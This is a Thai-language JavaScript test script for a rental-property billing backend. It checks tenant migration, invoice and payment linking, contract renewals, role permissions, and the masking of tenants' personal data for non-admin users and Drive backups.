  hor('211', '2025-05-01', { endDate: '2026-04-30', name: T.r211, moveOutDate: '2026-04-30', tenancyStatus: 'ย้ายออก' });
  hor('212', '2026-01-01', Object.assign({ endDate: '2026-12-31', name: T.r212h, nickname: 'ลับ', inCurrentList: true }, SECRET));
  // บิล/ใบเสร็จแบบเดิม (ยังไม่มี tenancyId) · เงินจริงผ่าน billPay.record
  inv('BI-2A01', '111', '2026-09', T.r111, 300000); inv('BI-2A02', '111', '2026-10', T.r111, 300000);
  pay('111', 400000, '2026-10-05');                                                  // ตัด 09 เต็ม + 10 อีก 100,000
  inv('BI-2B01', '112', '2026-08', T.r112old, 300000); inv('BI-2B02', '112', '2026-09', T.r112old, 300000);
  pay('112', 300000, '2026-09-05');                                                  // เก่าจ่าย 08 · 09 ค้าง
  setRoom('112', { tenant: T.r112new });
  inv('BI-2B03', '112', '2026-10', T.r112new, 320000);
  pay('112', 400000, '2026-11-02');                                                  // ใหม่จ่าย 10 เต็ม · เหลือเป็นเครดิต 80,000
  inv('BI-2C01', '114', '2026-10', T.r114, 280000);
  pay('114', 100000, '2026-10-20');
  inv('BI-2D01', '211', '2026-04', T.r211, 250000);                                  // ผู้เช่าเก่าห้องว่าง ยังค้าง
  inv('BI-2E01', '511', '2026-10', 'ไม่มีใครรู้จัก', 90000);                          // ห้องไม่มีข้อมูลเลย → ผูกไม่ได้
  inv('BI-2F01', '212', '2026-10', 'ชื่อที่ไม่ตรงใคร', 70000, 'ยกเลิก');             // บิลยกเลิก · ผูกตามช่วงวันที่
  const bal = () => { const m = {}; as('billPay.outstanding').data.rooms.forEach(r => { m[r.room] = [r.outstanding, r.credit, r.lateFeeEst, r.invoices.map(i => i.docNo)]; }); return m; };
  const draftOf = (room, month) => as('billInv.get', { month }).data.rooms.filter(r => r.room === room)[0];
  const dsum = d => [d.late && d.late.computedSatang, d.prevDue.map(x => [x.docNo, x.remaining]), d.credit, d.total, d.tenantChanged || false];
  const before = bal(), d114b = dsum(draftOf('114', '2026-11')), d112b = dsum(draftOf('112', '2026-11')), d111b = dsum(draftOf('111', '2026-11'));
  check('ก่อนย้ายข้อมูล: ใช้วิธีเดิม (เทียบชื่อ) · ห้อง 112 ผู้เช่าใหม่ไม่เห็นหนี้เก่า มีเครดิตของตัวเอง', [before['111'].slice(0, 2), before['112'].slice(0, 2), before['114'].slice(0, 2), before['211'].slice(0, 2)], [[200000, 0], [0, 80000], [180000, 0], [250000, 0]]);
  check('ก่อนย้ายข้อมูล: ไม่มีผู้เช่า/การเข้าพักใหม่ · outstanding มีฟิลด์ใหม่แต่ว่าง (เข้ากันกับหน้าจอเดิม)', [readRows_(SHEETS.TENANCIES).length, as('billPay.outstanding').data.rooms.filter(r => r.room === '112')[0].tenancyId, as('billPay.outstanding').data.rooms.filter(r => r.room === '112')[0].payerOptions], [0, '', [T.r112new, T.r112old]]);

  // ---- ตัวอย่าง (ไม่บันทึก) ----
  const snap = () => JSON.stringify([SHEETS.TENANTS, SHEETS.TENANCIES, SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.ROOMS, SHEETS.HORGA_TENANTS].map(n => readRows_(n)));
  const logN = readRows_(SHEETS.LOG).length, s0 = snap();
  const pv = as('tenancy.migratePreview');
  check('ตัวอย่างย้ายข้อมูล: ไม่เขียนอะไรเลย (ตาราง/ห้อง/บิล/ใบเสร็จ/ประวัติ/ธงย้ายแล้ว)', [snap() === s0, readRows_(SHEETS.LOG).length, !!PropertiesService.getScriptProperties().getProperty('TENANCY_MIGRATED_AT')], [true, logN, false]);
  const rp = pv.data;
  check('ตัวอย่าง: นับผู้เช่า/การเข้าพัก (Horga 6 + จาก Rooms 111, 114 = 8)', [pv.ok, rp.counts.tenants, rp.counts.tenancies, rp.counts.fromHorga, rp.counts.fromRooms], [true, 8, 8, 6, 2]);
  check('ตัวอย่าง: ห้อง → ผู้เช่าปัจจุบัน', rp.current.map(c => [c.room, c.name]), [['111', T.r111], ['112', T.r112new], ['114', T.r114], ['115', T.r115a], ['212', T.r212h]]);
  check('ตัวอย่าง: Horga ซ้อน 2 active (115) เลือกชื่อตรง Rooms แม้ไม่ใช่ตัวล่าสุด · แสดงทุกกรณี', rp.conflicts.map(c => [c.room, c.kept.name, c.ended.map(e => e.name), c.reason]), [['115', T.r115a, [T.r115b], 'ชื่อตรงกับทะเบียนห้อง']]);
  check('ตัวอย่าง: ห้องชื่อไม่ตรง Rooms (212)', rp.mismatches.map(m => [m.room, m.roomTenant, m.tenancyTenant]), [['212', T.r212room, T.r212h]]);
  check('ตัวอย่าง: ไม่มีห้องถูกข้าม · บิลผูกไม่ได้ = 511 และบิลยกเลิกชื่อไม่ตรง 212 (ไม่เดาตามช่วงวัน)', [rp.roomsSkipped, rp.unlinkedInvoices.map(i => [i.room, i.id])], [[], [['511', 'BI-2E01'], ['212', 'BI-2F01']]]);
  check('ตัวอย่าง: ยอดค้าง/เครดิต/ค่าปรับ ก่อน=หลัง ทุกห้อง', [rp.balanced, rp.diffRooms, rp.balances.every(b => b.same)], [true, [], true]);

  // ---- ยืนยันย้ายข้อมูล ----
  check('ยืนยัน: ผู้ที่ไม่ใช่ผู้ดูแลทำไม่ได้ (แก้ไขได้/ดูอย่างเดียว) · ตัวอย่างก็ผู้ดูแลเท่านั้น', [ed('tenancy.migrateApply').ok, vw('tenancy.migrateApply').ok, ed('tenancy.migratePreview').ok, readRows_(SHEETS.TENANCIES).length], [false, false, false, 0]);
  check('ยืนยันโดยไม่ส่งคีย์ตัวอย่าง (แม้ยอดเท่ากัน) → ปฏิเสธ · ไม่เขียนอะไร', [as('tenancy.migrateApply').ok, readRows_(SHEETS.TENANCIES).length], [false, 0]);
  const ap = as('tenancy.migrateApply', { previewKey: as('tenancy.migratePreview').data.previewKey });
  check('ยืนยัน: สร้าง 8 คน/8 การเข้าพัก · ผูกบิล 8 (ไม่รวม 511) · ผูกใบเสร็จ 4', [ap.ok, ap.data.created, ap.data.linked], [true, { tenants: 8, tenancies: 8 }, { invoices: 7, payments: 4 }]);
  const ten = () => readRows_(SHEETS.TENANCIES), by = (room, f) => ten().filter(t => t.room === room && (!f || f(t)));
  const nameOfT = t => readRows_(SHEETS.TENANTS).filter(x => x.id === t.tenantId)[0].name;
  check('การเข้าพักที่สร้าง: active ต่อห้องไม่เกิน 1 · 112 เก่า=ended มีวันย้ายออก · 115 คนที่ชื่อตรงเป็น active', [
    ['111', '112', '114', '115', '211', '212'].map(r => by(r, t => t.status === 'active').length), by('112', t => t.status === 'ended').map(t => [nameOfT(t), t.moveOutDate, t.contractEnd, t.depositSatang]),
    by('115', t => t.status === 'active').map(nameOfT), by('115', t => t.status === 'ended').map(t => [nameOfT(t), t.endReason])], [[1, 1, 1, 1, 0, 1], [[T.r112old, '2026-09-30', '2026-09-30', 300000]], [T.r115a], [[T.r115b, 'ข้อมูลซ้อนตอนย้ายข้อมูล']]]);
  check('ห้องไม่มีข้อมูล Horga (111/114) สร้างจาก Rooms: ที่มา rooms · วันเข้าอยู่ตาม Rooms · ไม่มีวันสิ้นสุดสัญญา', ['111', '114'].map(r => by(r)[0]).map(t => [t.source, t.moveInDate, t.contractEnd, nameOfT(t)]), [['rooms', '2026-03-01', '', T.r111], ['rooms', '2026-04-01', '', T.r114]]);
  check('ข้อมูลส่วนบุคคลจาก Horga ถูกคัดลอกครบ (212) + ไม่เปลี่ยนทะเบียนห้อง (ชื่อไม่ตรงยังคงเดิม)', [readRows_(SHEETS.TENANTS).filter(x => x.name === T.r212h).map(x => [x.idCard, x.phone, x.address, x.email, x.lineId, x.emergencyName, x.source])[0], readRows_(SHEETS.ROOMS).filter(r => r.room === '212')[0].tenant], [[SECRET.idCard, SECRET.phone, SECRET.address, SECRET.email, SECRET.lineId, SECRET.emergencyName, 'horga'], T.r212room]);
  const tc = (room, name) => by(room).filter(t => nameOfT(t) === name)[0];
  const invs = () => readRows_(SHEETS.BILL_INVOICES), invT = id => invs().filter(i => i.id === id)[0].tenancyId;
  check('บิลเดิมผูกถูกคน: 112 เดือนเก่า→คนเก่า เดือนใหม่→คนใหม่ · 111/114 ตามชื่อ · บิลยกเลิก 212 ผูกตามช่วงวันที่ · 511 ว่าง', [
    invT('BI-2B01') === tc('112', T.r112old).id, invT('BI-2B02') === tc('112', T.r112old).id, invT('BI-2B03') === tc('112', T.r112new).id, invT('BI-2A01') === tc('111', T.r111).id, invT('BI-2C01') === tc('114', T.r114).id,
    invT('BI-2D01') === tc('211', T.r211).id, invT('BI-2F01'), invT('BI-2E01')], [true, true, true, true, true, true, '', '']);
  const pays = () => readRows_(SHEETS.BILL_PAYMENTS);
  check('ใบเสร็จเดิมผูกถูกคน (112 จ่ายของเก่า→คนเก่า · จ่ายของใหม่→คนใหม่)', [pays().filter(p => p.room === '112').map(p => p.payerTenancyId === tc('112', p.payer).id)], [[true, true]]);
  check('ยอดค้าง/เครดิต/ค่าปรับ เท่าเดิมทุกห้อง หลังย้าย (ชุดข้อมูลเดียวกัน)', bal(), before);
  check('ร่างบิลเท่าเดิมหลังย้าย: ค่าปรับ/ยอดค้างเดิม/เครดิต/ยอดรวม (114 ค้าง · 112 เครดิตผู้เช่าใหม่ · 111)', [dsum(draftOf('114', '2026-11')), dsum(draftOf('112', '2026-11')), dsum(draftOf('111', '2026-11'))], [d114b, d112b, d111b]);
  check('รันซ้ำไม่สร้างซ้ำ (ตัวอย่างว่าง · ยืนยันซ้ำสร้าง 0 ผูก 0)', [as('tenancy.migratePreview').data.counts, (r => [r.created, r.linked])(as('tenancy.migrateApply', { previewKey: as('tenancy.migratePreview').data.previewKey }).data), readRows_(SHEETS.TENANTS).length, ten().length], [{ tenants: 0, tenancies: 0, fromHorga: 0, fromRooms: 0, invoicesLinked: 0, paymentsLinked: 0 }, [{ tenants: 0, tenancies: 0 }, { invoices: 0, payments: 0 }], 8, 8]);
  check('ยืนยันแล้ว: ธงย้ายแล้ว + หน้ารายการรู้ว่าย้ายแล้ว', [tenancyMigrated_(), as('tenant.list').data.migrated], [true, true]);

  // ---- บิลใหม่ผูกการเข้าพัก ----
  const t111 = tc('111', T.r111);
  const dn = draftOf('111', '2026-12');
  check('ร่างบิลใหม่ของห้อง 111 ได้ tenancyId + ชื่อผู้เช่าหลักของการเข้าพัก', [dn.status, dn.tenancyId === t111.id, dn.tenant], ['พร้อมออก', true, T.r111]);
  const isu = as('billInv.issue', { month: '2026-12', rooms: ['111'], expect: { '111': dn.total } });
  const issued = invs().filter(i => i.room === '111' && i.month === '2026-12')[0];
  check('ออกบิลใหม่: เก็บ tenancyId ของการเข้าพักปัจจุบัน · เลขเอกสารออกตามเดิม', [isu.data.results[0].ok, issued.tenancyId === t111.id, /^INV202612\d{6}$/.test(issued.docNo), issued.tenant], [true, true, true, T.r111]);

  // ---- คนใหม่ (แม้ชื่อซ้ำกับคนเก่า) ไม่เห็นหนี้/เครดิตของการเข้าพักเก่า ----
  const n112 = tc('112', T.r112new), o112 = tc('112', T.r112old);
  check('ห้อง 112 ก่อนเปลี่ยนคนอีกครั้ง: คนใหม่มีเครดิต 800 บาท · บิลคนเก่าค้าง 3,000 ไม่ถูกนับ', [bal()['112'].slice(0, 2), as('billPay.outstanding').data.rooms.filter(r => r.room === '112')[0].tenantChanged], [[0, 80000], true]);
  check('จบการเข้าพัก (ADMIN เท่านั้น): ต้องมีวันย้ายออก · Rooms ว่างตามการเข้าพัก', [ed('tenancy.end', { id: n112.id, moveOutDate: '2026-11-30' }).ok, as('tenancy.end', { id: n112.id, moveOutDate: '' }).ok, as('tenancy.end', { id: n112.id, moveOutDate: '2026-11-30', reason: 'ย้ายออกทดสอบ' }).ok,
    (r => [r.status, r.tenant, r.phone, r.moveIn])(readRows_(SHEETS.ROOMS).filter(x => x.room === '112')[0]), as('tenancy.end', { id: n112.id, moveOutDate: '2026-11-30' }).ok], [false, false, true, ['ว่าง', '', '', ''], false]);
  const ns = as('tenancy.save', { record: { room: '112', tenant: { name: T.r112new, phone: '0899990112' }, moveInDate: '2026-12-01', contractStart: '2026-12-01', contractMonths: 12, depositSatang: 320000 } });   // ชื่อซ้ำกับผู้เช่าที่ย้ายออก (กลับมาเช่าใหม่)
  const nn = ns.data.tenancy;
  check('เข้าพักใหม่ (ชื่อซ้ำกับคนที่ย้ายออก): วันสิ้นสุด 30 พ.ย. ปีถัดไป · Rooms ตามผู้เช่าใหม่', [ns.ok, nn.contractEnd, nn.contractStatus, (r => [r.status, r.tenant, r.phone, r.moveIn])(readRows_(SHEETS.ROOMS).filter(x => x.room === '112')[0])], [true, '2027-11-30', 'ยังไม่หมดสัญญา', ['มีผู้เช่า', T.r112new, '0899990112', '2026-12-01']]);
  const o2 = as('billPay.outstanding').data.rooms.filter(r => r.room === '112')[0];
  check('การเข้าพักใหม่ชื่อซ้ำ: ไม่เห็นหนี้เก่า/เครดิตเก่า · มีป้ายผู้เช่าเปลี่ยน · เครดิตของรอบเก่าเป็น "ของคนอื่น"', [o2.outstanding, o2.credit, o2.tenantChanged, o2.otherCredit, o2.otherTenant.map(x => x.docNo.slice(0, 9))], [0, 0, true, 80000, ['INV202609']]);
  check('ตัวเลือก "ชำระในนาม" แยกตามการเข้าพัก (คนชื่อเดียวกันสองรอบเป็นสองตัวเลือก) · ชื่อไม่ซ้ำในรายการชื่อเดิม', [o2.payerChoices.map(c => [c.name, c.tenancyId === nn.id ? 'ปัจจุบัน' : c.tenancyId === n112.id ? 'รอบก่อน' : c.tenancyId === o112.id ? 'คนเก่า' : '?']), o2.payerOptions], [[[T.r112new, 'ปัจจุบัน'], [T.r112old, 'คนเก่า'], [T.r112new, 'รอบก่อน']], [T.r112new, T.r112old]]);
  const ni = inv('BI-2G01', '112', '2026-11', T.r112new, 100000); updateRow_(SHEETS.BILL_INVOICES, ni._row, Object.assign({}, ni, { tenancyId: nn.id }));
  const pOld = pay('112', 100000, '2026-12-01', { payerTenancyId: o112.id });
  check('ชำระในนามการเข้าพักเก่า: ตัดบิลของคนเก่าเท่านั้น (ไม่แตะบิลของการเข้าพักปัจจุบัน)', [pOld.ok, pOld.data.payment.allocations.map(a => [a.invId, a.satang]), pOld.data.payment.payerTenancyId === o112.id, pOld.data.payment.payer], [true, [['BI-2B02', 100000]], true, T.r112old]);
  const pNew = pay('112', 60000, '2026-12-02');
  check('จ่ายปกติ: ตัดบิลของการเข้าพักปัจจุบัน · ไม่เหลือเครดิต', [pNew.data.payment.allocations.map(a => [a.invId, a.satang]), pNew.data.payment.payerTenancyId === nn.id, pNew.data.payment.creditAdded], [[['BI-2G01', 60000]], true, 0]);
  check('ชำระในนามที่ไม่ใช่ตัวเลือกของห้อง/รหัสผิด → ปฏิเสธ', [pay('112', 1000, '2026-12-02', { payerTenancyId: 'TC-ไม่มี' }).ok, pay('112', 1000, '2026-12-02', { payer: 'คนแปลกหน้า' }).ok, pay('112', 1000, '2026-12-02', { payerTenancyId: tc('111', T.r111).id }).ok], [false, false, false]);

  // ---- ทะเบียนห้อง ↔ การเข้าพัก ----
  const rl = () => as('tenancy.listRoom', { room: '112' }).data;
  check('หน้าต่างห้อง: การเข้าพักปัจจุบัน + ประวัติ + ไม่มีป้ายเตือนเมื่อชื่อตรง', [rl().active.id === nn.id, rl().tenancies.length, rl().mismatch], [true, 3, null]);
  setRoom('112', { tenant: 'ชื่อที่ถูกแก้จากที่อื่น' });
  check('Rooms ถูกแก้จากที่อื่นจนไม่ตรง → ป้ายเตือน (ไม่สร้าง/เปลี่ยนการเข้าพักเอง)', [rl().mismatch && rl().mismatch.kind, rl().active.id === nn.id, as('tenant.list').data.rows.filter(r => r.room === '112')[0].mismatch.kind], ['name', true, 'name']);
  check('ใช้ชื่อจากผู้เช่า: ADMIN เท่านั้น · เขียนทับ Rooms', [ed('tenancy.syncRoom', { room: '112' }).ok, as('tenancy.syncRoom', { room: '112' }).data.changed, readRows_(SHEETS.ROOMS).filter(x => x.room === '112')[0].tenant, rl().mismatch], [false, true, T.r112new, null]);
  setRoom('211', { status: 'ปิดปรับปรุง' });
  check('ห้องปิดปรับปรุงที่ไม่มีผู้เข้าพัก คงสถานะไว้เมื่อซิงก์ห้อง', [as('tenancy.syncRoom', { room: '211' }).ok, readRows_(SHEETS.ROOMS).filter(x => x.room === '211')[0].status], [true, 'ปิดปรับปรุง']);
  check('1 ห้อง active ได้ 1: บันทึกผู้เข้าพักใหม่ในห้องที่มีคนอยู่ → ปฏิเสธ', [ed('tenancy.save', { record: { room: '112', tenant: { name: 'คนอื่น' } } }).ok, readRows_(SHEETS.TENANCIES).filter(t => t.room === '112' && t.status === 'active').length], [false, 1]);
  setRoom('211', { status: 'ว่าง' });
  const ens = ed('tenancy.save', { record: { room: '211', tenant: { name: 'ผู้เข้าพักใหม่ 211', phone: '089 999 0211' }, moveInDate: '2026-12-05' } });
  check('EDITOR บันทึกผู้เข้าพักห้องว่างได้ · สร้างคน+การเข้าพัก · Rooms เป็นมีผู้เช่า', [ens.ok, ens.data && ens.data.tenancy.contractStatus, (r => [r.status, r.tenant, r.phone, r.moveIn])(readRows_(SHEETS.ROOMS).filter(x => x.room === '211')[0])], [true, 'ไม่มีวันสิ้นสุด', ['มีผู้เช่า', 'ผู้เข้าพักใหม่ 211', '0899990211', '2026-12-05']]);
  check('ตรวจข้อมูลผู้เช่า: ไม่มีชื่อ/เลขบัตรไม่ครบ/เบอร์ผิด/วันที่ผิด/สิ้นสุดก่อนเริ่ม → ปฏิเสธ', [ed('tenant.save', { record: { name: '' } }).ok, ed('tenant.save', { record: { name: 'ก', idCard: '123' } }).ok, ed('tenant.save', { record: { name: 'ก', phone: 'abc' } }).ok,
    ed('tenant.save', { record: { name: 'ก', birthDate: '4/3/2010' } }).ok, ed('tenancy.save', { record: { room: '514', tenant: { name: 'ก' }, contractStart: '2026-12-10', contractEnd: '2026-12-01' } }).ok], [false, false, false, false, false]);
  check('แก้ข้อมูลส่วนบุคคลของคนเดิม: ADMIN เท่านั้น (กันเขียนทับด้วยค่าที่ถูกปิดบัง)', [ed('tenant.save', { record: { id: ens.data.tenancy.tenantId, name: 'ถูกปิดบัง ก…' } }).ok, as('tenant.save', { record: { id: ens.data.tenancy.tenantId, nickname: 'เล็ก' } }).ok], [false, true]);

  // ---- ผู้พักร่วม · ต่อสัญญา ----
  const co = ed('tenancy.addCo', { tenancyId: nn.id, tenant: { name: 'ผู้พักร่วม ทดสอบ', phone: '0899990113' } });
  check('เพิ่มผู้พักร่วม (EDITOR) · ซ้ำ/ผู้เช่าหลักเป็นผู้พักร่วมไม่ได้', [co.ok, co.data.tenancy.coTenantIds.length, ed('tenancy.addCo', { tenancyId: nn.id, tenantId: co.data.tenancy.coTenantIds[0] }).ok, ed('tenancy.addCo', { tenancyId: nn.id, tenantId: nn.tenantId }).ok], [true, 1, false, false]);
  const rn1 = ed('tenancy.renew', { id: nn.id });
  check('ต่อสัญญา: เริ่ม = วันสิ้นสุดเดิม+1 · ระยะเท่าเดิม · เก็บรอบใน terms (รอบแรกรวมสัญญาเดิม)', [rn1.ok, rn1.data.tenancy.contractStart, rn1.data.tenancy.contractEnd, rn1.data.tenancy.terms.map(x => [x.start, x.months, x.end])], [true, '2027-12-01', '2028-11-30', [['2026-12-01', 12, '2027-11-30'], ['2027-12-01', 12, '2028-11-30']]]);
  const rn2 = ed('tenancy.renew', { id: nn.id, months: 6 });
  check('ต่อสัญญาอีกรอบ แก้ระยะเป็น 6 เดือน', [rn2.data.tenancy.contractStart, rn2.data.tenancy.contractEnd, rn2.data.tenancy.contractMonths, rn2.data.tenancy.terms.length], ['2028-12-01', '2029-05-31', 6, 3]);
  const lp = ed('tenancy.save', { record: { room: '514', tenant: { name: 'ปีอธิกสุรทิน' }, contractStart: '2027-02-28', contractMonths: 12 } });
  const lpR = ed('tenancy.renew', { id: lp.data.tenancy.id });
  const lpL = as('tenancy.save', { record: { id: lp.data.tenancy.id, contractStart: '2027-02-28', contractMonths: 12, contractEnd: '2028-02-28' } });
  const lpR2 = ed('tenancy.renew', { id: lp.data.tenancy.id });
  check('ต่อสัญญาข้ามปีอธิกสุรทิน: สิ้นสุด 27 ก.พ. 2028 → เริ่ม 28 ก.พ. · สิ้นสุด 28 ก.พ. 2028 → เริ่ม 29 ก.พ. 2028 สิ้นสุด 28 ก.พ. 2029', [lp.data.tenancy.contractEnd, lpR.data.tenancy.contractStart, lpR.data.tenancy.contractEnd, lpL.ok, lpR2.data.tenancy.contractStart, lpR2.data.tenancy.contractEnd], ['2028-02-27', '2028-02-28', '2029-02-27', true, '2028-02-29', '2029-02-28']);
  check('ต่อสัญญาไม่ได้เมื่อจบแล้ว/ไม่มีวันสิ้นสุดและไม่ระบุวันเริ่ม', [ed('tenancy.renew', { id: n112.id }).ok, ed('tenancy.renew', { id: ens.data.tenancy.id }).ok, ed('tenancy.renew', { id: ens.data.tenancy.id, start: '2026-12-05', months: 3 }).ok], [false, false, true]);
  check('ลบการเข้าพัก: มีบิลผูกอยู่ลบไม่ได้ · ต้องเป็น ADMIN + เหตุผล · ที่ไม่มีบิลลบได้และ Rooms กลับเป็นว่าง', [as('tenancy.remove', { id: nn.id, reason: 'ทดสอบลบ' }).ok, ed('tenancy.remove', { id: lp.data.tenancy.id, reason: 'ทดสอบลบ' }).ok, as('tenancy.remove', { id: lp.data.tenancy.id, reason: 'x' }).ok, as('tenancy.remove', { id: lp.data.tenancy.id, reason: 'ลบรายการทดสอบ' }).ok, readRows_(SHEETS.TENANCIES).filter(t => t.id === lp.data.tenancy.id).length, readRows_(SHEETS.ROOMS).filter(x => x.room === '514')[0].status], [false, false, false, true, 0, 'ว่าง']);

  // ---- ปิดบังข้อมูลส่วนบุคคลที่เซิร์ฟเวอร์ ----
  const full = as('tenant.get', { id: readRows_(SHEETS.TENANTS).filter(x => x.name === T.r212h)[0].id });
  check('ผู้ดูแลเห็นเต็ม (tenant.get)', [full.ok, full.data.tenant.name, full.data.tenant.idCard, full.data.tenant.phone, full.data.tenant.address, full.data.tenant.emergencyName], [true, T.r212h, SECRET.idCard, SECRET.phone, SECRET.address, SECRET.emergencyName]);
  const secrets = Object.keys(SECRET).map(k => SECRET[k]).concat([T.r212h]);
  const tid212 = full.data.tenant.id;
  [['ผู้แก้ไข', ed], ['ผู้ดูอย่างเดียว', vw]].forEach(([nm, fn]) => {
    const l = fn('tenant.list', { scope: 'all' }), g = fn('tenant.get', { id: tid212 }), r = fn('tenancy.listRoom', { room: '212' });
    const txt = JSON.stringify([l, g, r]);
    const row = l.data.rows.filter(x => x.room === '212')[0];
    check(nm + ': อ่านได้ · ชื่อย่อ เบอร์ 4 ตัวท้าย ชื่อเล่นเห็น', [l.ok, g.ok, r.ok, row.name, row.phone, row.nickname], [true, true, true, 'ชื่อ ใ…', '•••0001', 'ลับ']);
    check(nm + ': JSON ที่ส่งกลับไม่มีบัตร/เบอร์เต็ม/ที่อยู่/อีเมล/Line/ผู้ติดต่อฉุกเฉิน/ชื่อเต็มของผู้เช่า', secrets.filter(x => txt.indexOf(x) >= 0), []);
    check(nm + ': ไม่มีช่องส่วนบุคคลใน tenant.get', ['idCard', 'address', 'email', 'lineId', 'emergencyName', 'birthDate', 'vehicles', 'keycard'].filter(k => k in g.data.tenant), []);
  });
  check('ค้นด้วยชื่อเต็มโดยผู้ที่ไม่ใช่ผู้ดูแลไม่เจอ (ไม่เป็นช่องทางเดาชื่อ) · ผู้ดูแลเจอ', [ed('tenant.list', { scope: 'all', q: 'Horga ลับ' }).data.rows.length, as('tenant.list', { scope: 'all', q: 'Horga ลับ' }).data.rows.length], [0, 1]);
  check('tenant.list ตัวกรอง: ผู้เช่าปัจจุบัน/เก่า · สถานะสัญญา', [as('tenant.list').data.rows.every(r => r.status === 'active'), as('tenant.list', { scope: 'former' }).data.rows.every(r => r.status === 'ended'), as('tenant.list', { contractStatus: 'ไม่มีวันสิ้นสุด' }).data.rows.every(r => r.contractStatus === 'ไม่มีวันสิ้นสุด')], [true, true, true]);

  // ---- ไฟล์สำรอง: ข้อมูลส่วนบุคคลของ Tenants อยู่ Cloudflare เท่านั้น ----
  const priv = ['prefix', 'name', 'nickname', 'phone', 'idCard', 'birthDate', 'nationality', 'address', 'email', 'facebook', 'lineId', 'workplace', 'faculty', 'studentId', 'emergencyName', 'emergencyPhone', 'emergencyRelation', 'vehicles', 'keycard', 'note'];
  const drive = billBackupDump_(), dt = drive.sheets[SHEETS.TENANTS].filter(r => r.id === tid212)[0];
  check('สำรองลง Drive: แถว Tenants ไม่มีช่องส่วนบุคคลสักช่อง · เหลือรหัส/ที่มา', [!!dt, priv.filter(k => k in dt), dt.source, dt.horgaTenantId], [true, [], 'horga', '212|2026-01-01']);
  check('สำรองลง Drive: ไม่มีข้อความส่วนตัวหลุดที่ไหนในตาราง Tenants (บัตร/เบอร์/อีเมล/ที่อยู่/ชื่อเต็ม)', secrets.map(x => JSON.stringify(drive.sheets[SHEETS.TENANTS]).indexOf(x) >= 0), secrets.map(() => false));
  check('ไฟล์ Drive ระบุว่าตัดช่องส่วนบุคคล · Tenancies ไปครบ (รวมผูกบิล) · ค่าตั้งวันเตือนไปกับไฟล์', [drive.privacy[SHEETS.TENANTS], drive.sheets[SHEETS.TENANCIES].length, drive.sheets[SHEETS.BILL_INVOICES].filter(i => i.id === 'BI-2B03')[0].tenancyId === n112.id, drive.billSettings.some(r => r.key === 'tenancy_expiry_warn_days')], ['stripped', ten().length, true, true]);
  const local = exportAll_(), lt = local.sheets[SHEETS.TENANTS].filter(r => r.id === tid212)[0];
  check('ไฟล์ดาวน์โหลดของผู้ดูแล (exportAll_) เก็บครบ', [lt.name, lt.idCard, lt.phone, lt.address, 'privacy' in local], [T.r212h, SECRET.idCard, SECRET.phone, SECRET.address, false]);
  const beforeT = readRows_(SHEETS.TENANTS).filter(r => r.id === tid212)[0];
  importAll_({ data: { sheets: { [SHEETS.TENANTS]: drive.sheets[SHEETS.TENANTS] }, privacy: drive.privacy }, mode: 'replace' });
  const afterT = readRows_(SHEETS.TENANTS).filter(r => r.id === tid212)[0];
  check('กู้จากไฟล์ Drive (แทนที่): ข้อมูลส่วนบุคคลเดิมไม่หาย · จำนวนคนเท่าเดิม', [priv.every(k => String(afterT[k]) === String(beforeT[k])), readRows_(SHEETS.TENANTS).length], [true, local.sheets[SHEETS.TENANTS].length]);
  importAll_({ data: { sheets: { [SHEETS.TENANTS]: local.sheets[SHEETS.TENANTS].map(r => r.id === tid212 ? Object.assign({}, r, { nickname: 'จากไฟล์เต็ม' }) : r) } }, mode: 'replace' });
  check('กู้จากไฟล์ดาวน์โหลดเต็ม (แทนที่): ตามไฟล์ทุกช่อง', readRows_(SHEETS.TENANTS).filter(r => r.id === tid212)[0].nickname, 'จากไฟล์เต็ม');

  // ---- ยอดก่อน-หลังไม่เท่ากัน → ไม่ยอมยืนยันถ้าไม่รับทราบ (ล้างแล้วลองใหม่) ----
  [SHEETS.TENANTS, SHEETS.TENANCIES].forEach(clearSheet_);
  readRows_(SHEETS.BILL_INVOICES).forEach(r => { if (r.tenancyId) updateRow_(SHEETS.BILL_INVOICES, r._row, Object.assign({}, r, { tenancyId: '' })); });
  readRows_(SHEETS.BILL_PAYMENTS).forEach(r => { if (r.payerTenancyId) updateRow_(SHEETS.BILL_PAYMENTS, r._row, Object.assign({}, r, { payerTenancyId: '' })); });
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  setRoom('111', { tenant: 'ชื่อใน Rooms ไม่ตรง Horga' });
  hor('111', '2026-03-01', { name: T.r111, inCurrentList: true });       // Horga บอกว่าคนปัจจุบันคือ "หนึ่ง" แต่ Rooms/บิลใช้ชื่ออื่น
  const rp2 = as('tenancy.migratePreview').data;
  check('ยอดก่อน≠หลัง (ห้อง 111 ชื่อใน Rooms ไม่ตรง Horga): ตัวอย่างเตือน · ยืนยันโดยไม่รับทราบถูกปฏิเสธ · ไม่เขียนอะไร', [rp2.balanced, rp2.diffRooms.indexOf('111') >= 0, as('tenancy.migrateApply').ok, readRows_(SHEETS.TENANCIES).length], [false, true, false, 0]);
  check('รับทราบความต่างแล้วยืนยันได้', [as('tenancy.migrateApply', { acceptDifferences: true, previewKey: rp2.previewKey }).ok, readRows_(SHEETS.TENANCIES).length > 0], [true, true]);
}
onCloudflare_ = _cfHost;


console.log('\n── 2a-fix. รอบแก้ผลตรวจ: ห้องว่างหลังจบ · ซ้อนวัน · ปิดปรับปรุง · ย้ายข้อมูลซ้ำ · ยอดทุกฝ่าย ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  [SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.HORGA_TENANTS, SHEETS.TENANTS, SHEETS.TENANCIES].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_REMOVED_HORGA');
  const setRoom = (room, o) => { const r = readRows_(SHEETS.ROOMS).filter(x => x.room === room)[0]; updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, o)); };
  readRows_(SHEETS.ROOMS).forEach(r => updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, { status: 'ว่าง', tenant: '', phone: '', moveIn: '' })));
  ['311', '312', '314', '315', '316'].forEach(r => as('billRoom.save', { rooms: [r], patch: { rentRoom: 3000, rentFurniture: 0, elecMethod: 'ไม่เก็บ', waterMethod: 'ไม่เก็บ' } }));
  let seq = 9000;
